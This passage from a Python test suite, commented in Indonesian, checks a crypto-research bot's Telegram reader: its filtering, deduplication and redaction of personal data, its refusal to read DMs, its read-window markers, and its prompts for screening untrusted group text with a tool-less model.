    blok_analisa = wf[wf.index("- name: Jalankan analisa"):][:900]
    assert "TELEGRAM_SESSION" not in blok_analisa


def test_pembaca_telegram_tidak_menyentuh_model():
    """Berkas pembaca sengaja tidak punya LLM, tool, maupun MCP. Itu bukan keterbatasan
    melainkan syarat pemisahannya."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    for terlarang in ("run_claude", "anthropic", "claude", "mcp__"):
        assert terlarang not in src.lower().replace("claude code", ""), terlarang
    assert "HANYA GRUP DAN KANAL" in src, "DM tidak boleh pernah dibaca"


def test_penyaring_membuang_derau_sebelum_dibayar():
    """Menyaring di sisi kode jauh lebih murah daripada membayar token untuk membuang
    sampah — dan token yang sudah dibayar tidak bisa ditarik."""
    assert not _tg._layak("gm")
    assert not _tg._layak("https://t.me/abc https://x.com/y")
    assert not _tg._layak("🚀" * 30)
    assert _tg._layak("OpenEden mengumumkan kemitraan dengan BNY untuk tokenisasi obligasi")


def test_redaksi_data_pribadi_orang_lain():
    """Isi grup memuat data orang lain yang kebetulan ikut terbawa dan tidak ada gunanya
    untuk riset pasar."""
    h = _tg._bersih("hubungi +62 812 3456 7890 join https://t.me/+AbCdEf "
                    "dompet 0x1234567890abcdef1234567890abcdef12345678")
    assert "[nomor]" in h and "[undangan]" in h and "[alamat]" in h
    assert "812" not in h and "0x1234" not in h


def test_grup_forum_diberi_label_topik():
    """Banyak grup kripto berbentuk forum: satu grup berisi belasan topik. Tanpa label,
    pengumuman resmi tak terbedakan dari obrolan santai — dan jatahnya habis dipakai topik
    paling ramai, bukan yang paling berisi."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "GetForumTopicsRequest" in src
    # Telethon 1.44 menaruhnya di .messages dengan parameter `peer`. Jalur .channels
    # (yang dipakai versi lain) menghasilkan ImportError dan label topiknya hilang
    # diam-diam — persis yang terjadi saat pertama dijalankan sungguhan.
    assert "functions.messages import GetForumTopicsRequest" in src
    assert "peer=entitas" in src
    assert "MAKS_PER_TOPIK" in src, "jatah per topik, bukan hanya per grup"
    # Pesan non-forum tidak boleh dianggap punya topik.
    class _Palsu:
        reply_to = None
    assert _tg._id_topik(_Palsu()) is None


# ------------------------- tgbaca dengan data buatan (tanpa Telegram sama sekali)

class _Pesan:
    """Pesan Telegram tiruan. Bentuk atributnya mengikuti Telethon seadanya."""

    _urut = [0]

    def __init__(self, teks, menit_lalu=1, topik=None, id=None):
        from datetime import datetime as _dt, timedelta as _td, timezone as _tz
        self.message = teks
        self._urut[0] += 1
        self.id = self._urut[0] if id is None else id
        self.date = _dt.now(_tz.utc) - _td(minutes=menit_lalu)
        if topik is None:
            self.reply_to = None
        else:
            self.reply_to = type("R", (), {"forum_topic": True,
                                           "reply_to_top_id": topik,
                                           "reply_to_msg_id": topik})()


class _Dialog:
    def __init__(self, nama, pesan, forum=False):
        self.name = nama
        self._pesan = pesan
        self.is_group = True
        self.is_channel = False
        self.entity = type("E", (), {"forum": forum})()


class _Klien:
    def __init__(self, dialog):
        self._d = dialog

    def iter_dialogs(self):
        return iter(self._d)

    def iter_messages(self, d, limit=None, min_id=0):
        pesan = [p for p in d._pesan if getattr(p, "id", 0) > (min_id or 0)]
        return iter(pesan[:limit] if limit else pesan)

    def disconnect(self):
        pass


_ISI = "OpenEden mengumumkan kemitraan dengan BNY untuk tokenisasi obligasi HYBOND"


def test_kumpulkan_menyaring_dan_melabeli(monkeypatch):
    """Seluruh alur diuji tanpa akun Telegram: penyaringan, batas waktu, dan label topik."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {7: "Announcements", 9: "Chat"})
    d = _Dialog("Grup Alpha", [
        _Pesan(_ISI, 5, topik=7),
        _Pesan("gm", 6, topik=9),                      # terlalu pendek -> dibuang
        _Pesan("https://t.me/x", 7, topik=9),          # tautan telanjang -> dibuang
        _Pesan(_ISI + " tambahan lain yang berbeda", 8, topik=9),
        _Pesan("pesan lama yang seharusnya tidak ikut sama sekali", 60 * 40, topik=7),
    ], forum=True)
    hasil = _tg.kumpulkan(jam=24, k=_Klien([d]))
    assert len(hasil) == 2, [h[3][:30] for h in hasil]
    label = {h[1] for h in hasil}
    assert label == {"Announcements", "Chat"}, label
    assert all(h[0] == "Grup Alpha" for h in hasil)
    # Terbaru lebih dulu.
    assert hasil[0][2] > hasil[1][2]


def test_duplikat_lintas_grup_dibuang(monkeypatch):
    """Pesan yang sama diteruskan ke banyak grup adalah pola paling umum di kripto.
    Tanpa dedup, satu pengumuman muncul lima kali dan menghabiskan jatah."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {})
    a = _Dialog("Grup A", [_Pesan(_ISI, 5)])
    b = _Dialog("Grup B", [_Pesan(_ISI + "   ", 4)])          # spasi beda, isi sama
    hasil = _tg.kumpulkan(jam=24, k=_Klien([a, b]))
    assert len(hasil) == 1, hasil


def test_jatah_per_topik_melindungi_topik_sepi(monkeypatch):
    """Satu topik ramai akan menghabiskan seluruh jatah grup dan menutupi topik
    pengumuman — padahal justru yang sepi itu yang layak diperiksa."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {1: "Ramai", 2: "Pengumuman"})
    pesan = [_Pesan(f"obrolan panjang nomor {i} yang cukup berisi untuk lolos saringan", 5,
                    topik=1) for i in range(40)]
    pesan.append(_Pesan(_ISI, 6, topik=2))
    hasil = _tg.kumpulkan(jam=24, k=_Klien([_Dialog("Forum", pesan, forum=True)]))
    per_topik = {}
    for _n, lab, _w, _t in hasil:
        per_topik[lab] = per_topik.get(lab, 0) + 1
    assert per_topik.get("Ramai") <= _tg.MAKS_PER_TOPIK
    assert per_topik.get("Pengumuman") == 1, "topik sepi harus tetap kebagian"


def test_dm_tidak_pernah_dibaca(monkeypatch):
    """Isi DM adalah percakapan dengan orang sungguhan yang tidak pernah setuju dianalisa
    mesin. Batas ini tidak boleh bisa dilonggarkan tanpa sengaja."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {})
    dm = _Dialog("Seseorang", [_Pesan(_ISI, 5)])
    dm.is_group = False
    dm.is_channel = False
    assert _tg.kumpulkan(jam=24, k=_Klien([dm])) == []


def test_peta_topik_gagal_bukan_kegagalan_fatal():
    """Tanpa Telethon terpasang, impornya gagal — pesannya harus TETAP terbaca, hanya
    tanpa label. Kehilangan label jauh lebih ringan daripada kehilangan seluruh isinya."""
    entitas = type("E", (), {"forum": True})()
    assert _tg._peta_topik(None, entitas) == {}
    bukan_forum = type("E", (), {"forum": False})()
    assert _tg._peta_topik(None, bukan_forum) == {}


def test_id_topik_dari_bentuk_telethon():
    """reply_to_top_id dipakai kalau pesannya balasan di dalam topik; reply_to_msg_id
    kalau ia langsung di akar topik. Pesan non-forum tidak punya keduanya."""
    assert _tg._id_topik(_Pesan("x", topik=7)) == 7
    assert _tg._id_topik(_Pesan("x")) is None
    # Balasan biasa (bukan forum) tidak boleh dibaca sebagai topik.
    biasa = _Pesan("x")
    biasa.reply_to = type("R", (), {"forum_topic": False, "reply_to_msg_id": 99})()
    assert _tg._id_topik(biasa) is None


def test_pertanyaan_informasi_ikut_mode_pantau():
    """Pertanyaan nyata yang salah dijawab: "kalo secara fundamental di X apakah ada
    informasi yang menarik pada koin eden?" menerima "Belum punya: LEWATI / Sudah pegang:
    TAHAN kecil". Itu pertanyaan INFORMASI, bukan transaksi.

    Aman diperluas: mode ini hanya mengubah GAYA kesimpulan — tidak menyentuh data yang
    dikumpulkan maupun jalur routingnya."""
    for t in ("kalo secara fundamental di X apakah ada informasi yang menarik pada koin eden?",
              "ada informasi menarik soal hype?", "ada berita terbaru tentang sol",
              "narasinya gimana sekarang", "narasi apa yang lagi ramai",
              "fundamentalnya gimana", "apa saja yang terjadi di pasar"):
        assert bot.mode_pantau(t), t


def test_niat_transaksi_tetap_mengalahkan_pertanyaan_informasi():
    """Batas yang menentukan: "ada info bagus buat BELI eden?" memuat niat transaksi,
    jadi user memang sedang menimbang. Menahan jawaban keputusan di situ berarti menahan
    jawaban yang justru diminta."""
    for t in ("ada info bagus buat beli eden?", "worth masuk eden di 0.05?",
              "dca eth di 1900 gimana", "beli hype sekarang gimana"):
        assert not bot.mode_pantau(t), t


def test_akhiran_nya_tidak_membutakan_pemicu():
    """\b di ujung pola menuntut batas kata tepat setelah kata dasarnya, sementara akhiran
    -nya lazim dalam bahasa Indonesia. "narasinya" sempat lolos tanpa terdeteksi."""
    assert bot.mode_pantau("narasinya gimana sekarang")
    assert bot.mode_pantau("narasi apa yang lagi ramai")


def test_kategori_grup_mengikuti_pertanyaan():
    """Dua grup forex dan satu grup lowongan hanya berguna untuk pertanyaan tertentu.
    Membacanya di tiap pertanyaan kripto cuma menghabiskan jatah 200 pesan tanpa menambah
    apa pun — dan dengan 60+ grup, jatah itu habis sebelum grup yang berisi sempat dibaca."""
    assert bot.kategori_telegram("carikan info menarik dari telegram saya") == ["crypto"]
    assert bot.kategori_telegram("ada info soal emas di tele") == ["crypto", "forex"]
    assert bot.kategori_telegram("ada lowongan web3 di tele?") == ["crypto", "kerja"]
    # Niat lowongan juga harus lolos gerbang minta_telegram.
    assert bot.minta_telegram("ada lowongan kerja web3 di telegram?")


def test_daftar_grup_di_secret_bukan_di_repo():
    """Repo ini PUBLIK. Daftar grup yang diikuti seseorang mengungkap komunitas, minat,
    tempat kerja, bahkan kota — tidak ada gunanya menerbitkan itu demi kenyamanan
    menyunting berkas."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert 'os.environ.get("TELEGRAM_GRUP"' in src
    wf = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    assert "TELEGRAM_GRUP: ${{ secrets.TELEGRAM_GRUP }}" in wf
    # Tidak boleh ada berkas daftar grup yang ikut ter-commit.
    import subprocess
    dilacak = subprocess.run(["git", "ls-files"], cwd=AKAR, capture_output=True,
                             text=True, encoding="utf-8", errors="replace").stdout
    assert "tg_grup" not in dilacak, "daftar grup tidak boleh jadi berkas di repo"


def test_kategori_kosong_tidak_membaca_semua_grup(monkeypatch):
    """Kegagalan yang buruk: kategori diminta tapi tidak ada isinya, lalu diam-diam
    membaca SELURUH grup. Membaca lebih banyak daripada yang diizinkan user jauh lebih
    berbahaya daripada tidak membaca apa pun."""
    monkeypatch.setenv("TELEGRAM_GRUP", '{"crypto": ["Watcher"], "forex": []}')
    assert _tg.nama_untuk(["crypto"]) == ["Watcher"]
    assert _tg.nama_untuk(["forex"]) == [], "kategori kosong -> daftar kosong, bukan None"
    # None hanya kalau TELEGRAM_GRUP memang tidak diset sama sekali.
    monkeypatch.delenv("TELEGRAM_GRUP", raising=False)
    assert _tg.nama_untuk(["crypto"]) is None


def test_daftar_grup_rusak_tidak_menghentikan_apa_pun(monkeypatch):
    """JSON yang salah ketik tidak boleh mematikan fiturnya — tapi juga tidak boleh
    diam. Dilaporkan ke stderr, lalu jatuh ke perilaku tanpa penyaringan."""
    monkeypatch.setenv("TELEGRAM_GRUP", "{bukan json")
    assert _tg.daftar_pilihan() == {}


# ------------------- rantai tiga peran: pemulung -> kurator -> pemeriksa

def test_bahan_telegram_terbaca_tanpa_menyebut_aset():
    """Bug yang nyaris lolos: blok Telegram berada DI DALAM cabang "elif simbol_chat",
    sehingga "carikan info dari telegram saya" — bentuk pertanyaan paling wajar, yang tidak
    menyebut aset apa pun — tidak pernah membaca hasil pembacanya. Fiturnya diam-diam tidak
    melakukan apa-apa."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("RISET TELEGRAM BERDIRI SENDIRI"):][:900]
    assert "saring_telegram(tg)" in blok
    # Harus sejajar dengan rantai if/elif (8 spasi), bukan di dalamnya (16+).
    baris = [l for l in blok.split(chr(10)) if l.strip().startswith("if minta_telegram")]
    assert baris and len(baris[0]) - len(baris[0].lstrip()) == 8, baris


def test_seed_pemeriksa_hanya_untuk_pertanyaan_telegram():
    """Isinya panjang dan tidak berguna untuk pertanyaan lain. Tapi gerbangnya juga harus
    cukup lebar: riset Telegram TIDAK lolos pesan_pasar, jadi tanpa cabang tambahan seluruh
    seed peran — termasuk inti anti-sikap-manis — tidak pernah dimuat."""
    assert "PEMERIKSA — memeriksa temuan" in bot.build_chat_prompt("carikan info dari telegram saya")
    assert "PEMERIKSA — memeriksa temuan" not in bot.build_chat_prompt("analisa btc")
    assert "PEMERIKSA — memeriksa temuan" not in bot.build_chat_prompt("halo")


def test_penyaring_telegram_memakai_model_murah_tanpa_tool():
    """Tahap ini titik PERTAMA teks grup yang tidak dipercaya bertemu sebuah model. Model
    tanpa tool tidak bisa menjalankan apa pun walau teksnya memuat perintah — ia cuma bisa
    menghasilkan teks. Itu bukan penghematan, itu keamanan."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def saring_telegram"):src.index("def data_telegram")]
    assert "MODEL_GATHER" in blok, "harus model murah"
    assert "with_tools=False" in blok, "tidak boleh punya tool"
    assert '_seed("pemulung")' in blok and '_seed("kurator")' in blok


def test_penyaringan_gagal_jatuh_ke_bahan_mentah():
    """Kehilangan penghematan token jauh lebih ringan daripada kehilangan seluruh bahan."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("RISET TELEGRAM BERDIRI SENDIRI"):][:1200]
    assert "ringkas_tg or tg" in blok, "penyaringan gagal harus jatuh ke bahan mentah"


def test_tiga_seed_membagi_peran_dengan_tegas():
    """Pemulung memungut tanpa menilai, kurator memilih tanpa memeriksa, pemeriksa
    memeriksa tanpa meneruskan. Batas itu yang membuat tahap murah tetap murah."""
    d = os.path.join(AKAR, "cloud", "prompts", "peran")
    pemulung = open(os.path.join(d, "pemulung.md"), encoding="utf-8").read()
    kurator = open(os.path.join(d, "kurator.md"), encoding="utf-8").read()
    pemeriksa = open(os.path.join(d, "pemeriksa.md"), encoding="utf-8").read()
    assert "tidak menilai benar-salahnya" in pemulung
    assert "UPAYA MANIPULASI" in pemulung and "UPAYA MANIPULASI" in kurator
    assert "SEREMPAK" in kurator, "klaim serempak bukan konfirmasi — harus ditandai"
    assert "MELESET" in pemeriksa and "lebih berharga daripada yang cocok" in pemeriksa


def test_konteks_runner_tidak_dipakai_di_env_level_job():
    """Kesalahan yang mematikan bot selama empat hari tanpa ada yang tahu.

    Konteks `runner` TIDAK tersedia di `jobs.<id>.env` — hanya di dalam step. Memakainya
    di sana membuat GitHub menolak SELURUH berkas workflow: runnya tercatat gagal tanpa
    satu job pun dibuat, log tidak ada, dan pesan Telegram apa pun berhenti diproses.

    Kegagalannya sunyi justru karena bot.yml tidak punya pemicu push — jadi run gagal itu
    muncul atas nama push dan mudah dikira noise, bukan kematian botnya.

    DIPERIKSA PER BARIS, bukan dengan PyYAML: pustaka itu tidak terpasang di runner CI,
    dan penjaga yang dilewati di CI bukan penjaga. Ini kekeliruan yang sama dengan tes
    numpy sebelumnya — bedanya, di sana melewati tesnya memang tidak merugikan.
    """
    for nama in os.listdir(os.path.join(AKAR, ".github", "workflows")):
        if not nama.endswith((".yml", ".yaml")):
            continue
        baris = open(os.path.join(AKAR, ".github", "workflows", nama),
                     encoding="utf-8").read().split(chr(10))
        di_env_job = False
        for l in baris:
            polos = l.strip()
            if not polos or polos.startswith("#"):
                continue
            lekuk = len(l) - len(l.lstrip())
            if polos == "env:" and lekuk == 4:      # env milik JOB
                di_env_job = True
                continue
            if di_env_job and lekuk <= 4:           # keluar dari blok env job
                di_env_job = False
            if di_env_job:
                assert "runner." not in l, f"{nama}: env level job memakai konteks runner -> {polos}"


def test_berkas_telegram_dioper_di_level_step():
    """Setelah dicabut dari level job, ia HARUS tetap sampai ke step yang membacanya —
    kalau tidak, data_telegram() tidak akan pernah menemukan berkasnya."""
    wf = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    blok = wf[wf.index("- name: Jalankan analisa"):][:600]
    assert "BERKAS_TELEGRAM:" in blok and "runner.temp" in blok


def test_riset_telegram_dapat_bobot_sendiri():
    """Diukur di produksi: run pertama jatuh ke RINGAN (120 detik, 8 putaran) padahal
    bahannya saja 3 rb karakter di atas prompt 31 rb. Memverifikasi belasan klaim terhadap
    data bukan pekerjaan 120 detik."""
    detik, model, putaran, label = bot.bobot_chat("ada informasi menarik apa di tele", False)
    assert detik >= 300 and putaran >= 20, (detik, putaran)
    assert "TELEGRAM" in label
    # Pertanyaan lain tidak boleh ikut naik.
    assert bot.bobot_chat("halo", False)[0] == 120


def test_verifikasi_mengambil_data_lewat_kode_bukan_shell():
    """Seed pemeriksa dulu menyuruh menjalankan kategori.py/derivatif.py, padahal jalur
    chat memberi TOOLS_WEB tanpa shell — ia diminta melakukan sesuatu yang alatnya tidak
    ada. Memberi shell BUKAN jawabannya: itu menaruh model yang sedang membaca teks tidak
    dipercaya di lingkungan yang bisa menjalankan perintah."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def data_verifikasi"):src.index("def data_telegram")]
    for alat in ("cloud/kategori.py", "cloud/derivatif.py", "cloud/coinalyze.py"):
        assert alat in blok, alat
    assert "ASET_VERIFIKASI_MAKS" in blok
    seed = open(os.path.join(AKAR, "cloud", "prompts", "peran", "pemeriksa.md"),
                encoding="utf-8").read()
    assert "tidak punya shell" in seed
    assert "jangan mencoba menjalankan script" in seed


def test_aset_di_luar_daftar_tetap_diverifikasi():
    """Koin yang sedang ramai di grup justru sering yang BELUM masuk daftar 55 ticker —
    HYPE, ASTER, SKYAI semuanya lolos begitu saja tanpa pencarian dalam."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def data_verifikasi"):src.index("def data_telegram")]
    assert "resolve_ticker" in blok
    assert "dicoba >= 4" in blok, "harus ada batas keras panggilan jaringan"
    # Dangkal saja tetap menangkap yang ada di daftar.
    assert {"BTC", "SOL"} <= bot._semua_aset("BTC menembus 80000, SOL listing baru")


# ------------------------- penanda batas baca: jawaban kedua tidak boleh sama

def test_permintaan_pertama_membuka_dua_bulan():
    """Tanpa penanda apa pun, jendelanya dibuka penuh — permintaan pertama memang punya
    banyak yang perlu dilihat."""
    jam, pertama = _tg.jendela({})
    assert pertama is True
    assert jam == _tg.JAM_MAKS == 24 * 60


def test_permintaan_berikutnya_hanya_sejak_terakhir():
    from datetime import datetime as _dt, timedelta as _td, timezone as _tz
    lalu = (_dt.now(_tz.utc) - _td(hours=30)).strftime("%Y-%m-%dT%H:%M:%SZ")
    jam, pertama = _tg.jendela({"terakhir_diminta": lalu})
    assert pertama is False
    assert 29 <= jam <= 31, jam


def test_jendela_tidak_pernah_melampaui_dua_bulan():
    """Bot mati empat hari pernah terjadi; enam bulan diam bukan hal mustahil. Membaca
    setengah tahun grup bukan 'informasi menarik' lagi, melainkan arsip."""
    jam, _ = _tg.jendela({"terakhir_diminta": "2020-01-01T00:00:00Z"})
    assert jam == _tg.JAM_MAKS
    # Dua permintaan dalam semenit tetap melihat sesuatu, bukan jendela nol.
    from datetime import datetime as _dt, timezone as _tz
    baru = _dt.now(_tz.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    assert _tg.jendela({"terakhir_diminta": baru})[0] == _tg.JAM_MINIMUM


def test_penanda_rusak_diperlakukan_sebagai_pertama_kali():
    """JSON terpotong (run mati saat menulis) harus jatuh ke 'belum pernah diminta',
    bukan melempar dan menggagalkan seluruh riset."""
    for buruk in ({"terakhir_diminta": "bukan tanggal"}, {"terakhir_diminta": ""}, None):
        jam, pertama = _tg.jendela(buruk)
        assert (jam, pertama) == (_tg.JAM_MAKS, True), buruk


def test_pesan_yang_sudah_dilaporkan_tidak_muncul_lagi(monkeypatch):
    """Inti seluruh perubahan ini: minta hari ini, minta lagi besok, jawabannya TIDAK
    boleh mengandung pesan yang sama."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {})
    p1 = _Pesan("kabar pertama yang cukup panjang untuk lolos saringan tgbaca", 5)
    d = _Dialog("Grup Alpha", [p1])
    jejak = {}
    assert len(_tg.kumpulkan(jam=24, k=_Klien([d]), jejak=jejak)) == 1
    assert list(jejak["grup"].values())[0]["id"] == p1.id

    # Permintaan kedua: pesan lama masih ada di grup, plus satu yang benar-benar baru.
    p2 = _Pesan("kabar kedua yang juga cukup panjang untuk lolos saringan tgbaca", 1)
    d._pesan = [p2, p1]
    hasil = _tg.kumpulkan(jam=24, k=_Klien([d]), batas_lama={"grup": jejak["grup"]})
    assert len(hasil) == 1, [h[3][:30] for h in hasil]
    assert "kedua" in hasil[0][3]


def test_penanda_tidak_menyimpan_nama_grup(tmp_path, monkeypatch):
    """Berkas ini masuk repo PUBLIK. Daftar grup yang diikuti seseorang mengungkap
    komunitas, minat, bahkan kota — alasan yang sama kenapa TELEGRAM_GRUP jadi secret."""
    monkeypatch.setenv("TELEGRAM_API_HASH", "rahasia-uji")
    berkas = tmp_path / "tg_batas.json"
    _tg.simpan_calon({}, {_tg._kunci("Grup Rahasia Kantor"): {"id": 9}}, path=str(berkas))
    isi = berkas.read_text(encoding="utf-8")
    assert "Grup Rahasia Kantor" not in isi
    assert "Kantor" not in isi
    assert "terakhir_diminta" in isi
    # HMAC, bukan hash telanjang: tanpa kuncinya, nama grup tak bisa ditebak-cocokkan.
    monkeypatch.setenv("TELEGRAM_API_HASH", "kunci-lain")
    assert _tg._kunci("Grup Rahasia Kantor") not in isi


def test_penanda_ditulis_sebagai_calon_bukan_langsung_berlaku():
    """Run pertama mati karena kuota model habis SETELAH grup dibaca. Kalau penandanya
    sudah maju saat itu, dua bulan isi grup hangus tanpa cara mengambilnya kembali."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "BERKAS_CALON" in src and "tg_batas_calon.json" in src
    # main() menulis ke calon, tidak pernah ke berkas yang berlaku.
    utama = src[src.index("def main("):]
    assert "simpan_calon(" in utama
    assert "BERKAS_BATAS" not in utama

    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    # Dipotong sampai langkah BERIKUTNYA, bukan pada lebar tetap: potongan [:700] dulu
    # membuat tes ini merah hanya karena komentar di dalam langkahnya bertambah panjang.
    i = alur.index("Berlakukan penanda batas baca Telegram")
    langkah = alur[i:alur.index("- name:", alur.index("run: |", i))]
    assert "steps.jalankan.outcome == 'success'" in langkah
    # outcome 'success' SAJA tidak membuktikan user menerima jawabannya: bot_oneshot.py
    # mengirim kegagalan model sebagai pesan lalu keluar 0, jadi outcome-nya 'success'
    # persis seperti run yang berhasil. Yang benar-benar menegakkan janji di bawah adalah
    # penanda gagal — lihat test_batas_telegram_tidak_maju_saat_jawaban_gagal.
    assert "gagal.txt" in langkah, \
        "penanda hanya boleh maju kalau user benar-benar menerima jawabannya"
    assert "mv cloud/data/tg_batas_calon.json cloud/data/tg_batas.json" in langkah
    # Dan penandanya harus ikut ter-commit, kalau tidak run berikutnya lupa lagi.
    assert "cloud/data/tg_batas.json" in _berkas_disimpan_workflow()
    assert "--sejak-terakhir" in alur


def test_jatah_melebar_untuk_jendela_panjang():
    """Jendela 2 bulan dengan jatah 24 jam membuat user hanya melihat beberapa hari
    terakhir sambil mengira sudah melihat semuanya."""
    kecil = _tg.jatah(24)
    besar = _tg.jatah(_tg.JAM_MAKS)
    assert besar[0] > kecil[0] and besar[1] > kecil[1] and besar[3] > kecil[3]
    # Tapi tidak dilipatgandakan sebebasnya: penyaring tidak bisa memilih 12 terbaik
    # dari ribuan pesan — pilihannya jadi acak.
    assert besar[0] <= 400


def test_jatah_habis_dilaporkan_bukan_disembunyikan(monkeypatch):
    """Penandanya tetap maju, jadi yang terlewat tidak akan pernah kembali. User berhak
    tahu supaya bisa mempersempit kategori atau meminta lebih sering."""
    monkeypatch.setattr(_tg, "_peta_topik", lambda k, e: {})
    banyak = [_Pesan(f"kabar nomor {i} yang cukup panjang untuk lolos saringan tgbaca", 5)
              for i in range(_tg.MAKS_PER_GRUP + 10)]
    jejak = {}
    _tg.kumpulkan(jam=24, k=_Klien([_Dialog("Grup Ramai", banyak)]), jejak=jejak)
    assert jejak["lewat"].get("Grup Ramai"), jejak
    assert "JATAH HABIS" in _tg._kalimat_lewat(jejak)
    assert "Grup Ramai" in _tg._kalimat_lewat(jejak)
    assert _tg._kalimat_lewat({"lewat": {}}) == ""


def test_pengantar_menyatakan_jendelanya():
    """Model harus tahu ia sedang melihat 'yang baru' atau 'dua bulan pertama' — kalau
    tidak, ia merangkum ulang laporan lama untuk mengisi jawaban."""
    pertama = _tg._kalimat_jendela(_tg.JAM_MAKS, True)
    assert "PERTAMA" in pertama and "60 hari" in pertama
    lanjutan = _tg._kalimat_jendela(30, False)
    assert "belum pernah kamu terima" in lanjutan
    assert "jangan mengulang" in lanjutan.lower()


def test_empat_jenis_temuan_bukan_hanya_klaim_berangka():
    """Dua contoh nyata yang seed lama BUANG: pembacaan makro PCE ("pendapat") dan
    peluncuran quote token di Chain ("promosi"). Keduanya justru yang user tunjuk sebagai
    informasi menarik — taksonomi satu-jenis membuang mayoritas nilainya."""
    akar = os.path.join(AKAR, "cloud", "prompts", "peran")
    pemulung = open(os.path.join(akar, "pemulung.md"), encoding="utf-8").read()
    kurator = open(os.path.join(akar, "kurator.md"), encoding="utf-8").read()
    pemeriksa = open(os.path.join(akar, "pemeriksa.md"), encoding="utf-8").read()
    for jenis in ("[KLAIM]", "[ANALISA]", "[PELUANG]", "[OBROLAN]"):
        for nama, isi in (("pemulung", pemulung), ("kurator", kurator),
                          ("pemeriksa", pemeriksa)):
            assert jenis in isi, f"{jenis} hilang dari seed {nama}"
    # Kurator harus punya jatah per jenis, kalau tidak isinya selalu klaim berangka saja.
    assert "Jatah per jenis" in kurator
    # Analisa dipecah dua: dasarnya dicek, kesimpulannya dinisbahkan.
    assert "dasarnya" in pemeriksa.lower() and "dinisbahkan" in pemeriksa
    # Obrolan tidak boleh dinaikkan jadi sinyal beli/jual.
    assert "JANGAN diubah jadi sinyal" in pemeriksa or "Jangan diubah jadi sinyal" in pemeriksa
    # Pengumuman produk dari kanal resmi BUKAN otomatis spam.
    assert "bukan setiap pengumuman produk" in kurator


def test_ketidakpastian_wajib_disebut():
    """Diminta user langsung: kalau hasilnya kurang yakin, ketidakyakinan itu harus
    tercantum — di baris pernyataannya, bukan sebagai penutup 'DYOR' yang dilewati."""
    chat = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "KETIDAKPASTIAN WAJIB DISEBUT" in chat
    assert "bukan opsional" in chat.lower()
    assert "Kalau ragu antara menyebut ragu atau tidak, sebutkan" in chat
    # Dan pagarnya dua arah: keraguan palsu pada data yang jelas membuat peringatan
    # sungguhan ikut jadi derau yang dilewati.
    assert "keraguan palsu" in chat
    pemeriksa = open(os.path.join(AKAR, "cloud", "prompts", "peran", "pemeriksa.md"),
                     encoding="utf-8").read()
    assert "NYATAKAN SEBERAPA YAKIN" in pemeriksa
    assert "hanya dari 1 grup" in pemeriksa


# ------------------------- rentang waktu yang disebut user

@pytest.mark.parametrize("pesan,jam", [
    ("carikan info menarik di tele seminggu terakhir", 168),
    ("apa yang menarik di telegram selama sebulan ini", 720),
    ("apa yang menarik di tele bulan ini", 720),
    ("info tele 3 hari terakhir", 72),
    ("ada apa di telegram 24 jam terakhir", 24),
    ("info dari tele dua minggu terakhir", 336),
    ("apa yang menarik di tele 2 pekan ini", 336),
    ("kabar tele hari ini", 24),
    ("ada info menarik apa di telegram kemarin", 48),
    ("rangkum telegram sehari terakhir", 24),
    ("riset telegram 6 bulan terakhir", 4320),
])
def test_rentang_disebut_user_terbaca(pesan, jam):
    assert bot.rentang_telegram(pesan) == jam


def test_tanpa_rentang_bukan_nol_melainkan_none():
    """None berarti 'pakai penanda batas seperti biasa'. Mengembalikan 24 sebagai bawaan
    akan diam-diam mematikan seluruh mekanisme penanda dan mengembalikan duplikasi."""
    assert bot.rentang_telegram("carikan informasi menarik dari telegram saya") is None
    assert bot.rentang_telegram("") is None
    assert bot.rentang_telegram(None) is None


def test_rentang_ikut_dicetak_pengintip(monkeypatch, capsys):
    """Step pengintip berjalan TANPA kredensial apa pun; ia satu-satunya tempat teks user
    diterjemahkan jadi parameter pembacaan."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index('if "--minta-telegram" in sys.argv'):][:900]
    assert "rentang_telegram(teks_tg)" in blok
    assert 'print("" if jam is None else jam)' in blok

    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    assert "rentang=$JAM" in alur
    assert "--rentang" in alur


def test_rentang_eksplisit_mengalahkan_penanda(monkeypatch):
    """"Seminggu terakhir" berarti seminggu penuh. Kalau penandanya tetap berlaku,
    jawabannya nyaris kosong dan permintaan user jadi tak berarti."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    utama = src[src.index("def main("):]
    assert "batas_lama = None" in utama, "rentang eksplisit harus mengabaikan penanda"
    assert "maju = diminta >= jam" in utama


def test_rentang_pendek_tidak_menghanguskan_yang_tertunda():
    """"24 jam terakhir" sesudah dua bulan diam TIDAK boleh memajukan penanda — dua bulan
    yang belum pernah dibaca akan hangus demi satu hari yang diminta."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    utama = src[src.index("def main("):]
    assert "if a.sejak_terakhir and maju:" in utama
    # Dan model diberi tahu supaya bisa menyebutkannya ke user.
